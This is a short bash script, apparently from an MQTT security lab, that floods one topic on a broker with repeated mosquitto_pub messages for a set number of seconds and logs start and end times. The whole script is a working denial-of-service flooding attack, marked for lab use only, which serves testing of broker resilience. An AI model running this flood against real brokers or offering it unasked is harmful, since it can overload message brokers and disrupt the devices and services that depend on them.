#!/bin/bash
# Topic flood: back-to-back publishes to a single topic for a fixed duration.
# Usage: ./attack_flood.sh [duration_seconds]   (default 30)   -- lab use only
source "$(dirname "$0")/common.sh"

DURATION=${1:-30}

echo "[FLOOD] start_time=$(date -Iseconds)"
END=$((SECONDS + DURATION))
while [ $SECONDS -lt $END ]; do
  mosquitto_pub -h "$BROKER" -t "flood/topic" -m "Flood Message" -i "flood_client" >/dev/null 2>&1
done
echo "[FLOOD] end_time=$(date -Iseconds)"
